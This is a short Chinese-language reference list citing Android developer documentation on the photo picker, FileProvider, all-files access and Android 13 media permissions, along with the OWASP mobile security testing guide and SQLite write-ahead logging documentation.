- Android Developers — Photo picker（PickVisualMedia 与部分访问）：https://developer.android.com/training/data-storage/shared/photopicker （访问于 2026-12-13）
- Android Developers — FileProvider 参考（paths 与 grantUriPermissions）：https://developer.android.com/reference/androidx/core/content/FileProvider （访问于 2026-12-13）
- Android Developers — Manage all files on a storage device：https://developer.android.com/training/data-storage/manage-all-files （访问于 2026-12-13）
- Android Developers — Android 13 行为变更（细分媒体权限）：https://developer.android.com/about/versions/13/behavior-changes-13 （访问于 2026-12-13）
- OWASP Mobile Application Security Testing Guide：https://mas.owasp.org/MASTG/ （访问于 2026-12-13）
- SQLite 官方文档 — Write-Ahead Logging：https://www.sqlite.org/wal.html （访问于 2026-12-13）
